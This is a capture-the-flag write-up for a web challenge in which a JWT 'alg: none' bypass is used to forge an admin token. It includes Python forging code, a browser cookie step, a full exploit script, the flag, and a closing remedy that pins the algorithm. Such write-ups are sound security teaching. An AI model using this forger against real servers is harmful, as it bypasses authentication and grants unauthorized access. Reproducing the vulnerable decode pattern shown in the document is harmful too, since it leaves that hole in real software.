# Writeup: Token Trouble

**Category:** Web Exploitation — JWT Algorithm Confusion
**Difficulty:** Hard
**Flag:** `hoot{jwt_alg_n0n3_byp4ss}`

---

## Overview

The application issues a JSON Web Token (JWT) when you request access.
The token contains `{"role": "guest"}` and is signed with HS256.

The server's verification code accepts `alg: none` — meaning a token with
no algorithm and no signature is treated as valid. An attacker can forge
an admin token without knowing the secret key.

---

## Step 1 — Get a guest token

Click "Get Access Token" on the home page. The server sets a `token` cookie.

Open browser DevTools → Application → Cookies and copy the token value.
It looks like three Base64URL-encoded segments separated by dots:

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9
.eyJyb2xlIjoiZ3Vlc3QiLCJ1c2VyIjoidmlzaXRvciJ9
.SIGNATURE
```

---

## Step 2 — Decode and inspect

Paste the token into [jwt.io](https://jwt.io) or decode manually:

```python
import base64, json

token = "<paste token here>"
parts = token.split('.')

def decode(s):
    s += '=' * (4 - len(s) % 4)
    return json.loads(base64.urlsafe_b64decode(s))

print(decode(parts[0]))  # {"alg": "HS256", "typ": "JWT"}
print(decode(parts[1]))  # {"role": "guest", "user": "visitor"}
```

---

## Step 3 — Forge an admin token (alg: none bypass)

Craft a new token:
- Header: `{"alg": "none", "typ": "JWT"}`
- Payload: `{"role": "admin", "user": "visitor"}`
- Signature: empty (nothing after the final dot)

```python
import base64, json

def b64url(data):
    if isinstance(data, dict):
        data = json.dumps(data, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

header  = {"alg": "none", "typ": "JWT"}
payload = {"role": "admin", "user": "visitor"}

forged = f"{b64url(header)}.{b64url(payload)}."
print(forged)
```

---

## Step 4 — Use the forged token

Set the `token` cookie to the forged value and navigate to `/portal`.

**Browser console:**
```javascript
document.cookie = "token=<forged_token>; path=/";
```

Then reload `/portal`. The server decodes the header, sees `alg: none`,
skips signature verification, and grants admin access.

---

## Complete Script

```python
import base64, json, requests

BASE = "http://<challenge-url>"

def b64url(data):
    if isinstance(data, dict):
        data = json.dumps(data, separators=(',',':')).encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

header  = {"alg": "none", "typ": "JWT"}
payload = {"role": "admin", "user": "visitor"}
token   = f"{b64url(header)}.{b64url(payload)}."

r = requests.get(f"{BASE}/portal", cookies={"token": token})
print(r.text)
```

---

## Flag

```
hoot{jwt_alg_n0n3_byp4ss}
```

---

## Key Takeaway

Never accept `alg: none` or allow the algorithm to be specified by the client.
The server must enforce a specific algorithm and reject tokens that specify
anything else. Modern JWT libraries (e.g., PyJWT ≥ 2.0) reject `none` by
default — always pin the expected algorithm explicitly:

```python
# SAFE
jwt.decode(token, secret, algorithms=["HS256"])

# VULNERABLE — lets the token dictate the algorithm
jwt.decode(token, secret, algorithms=jwt.algorithms.get_default_algorithms())
```
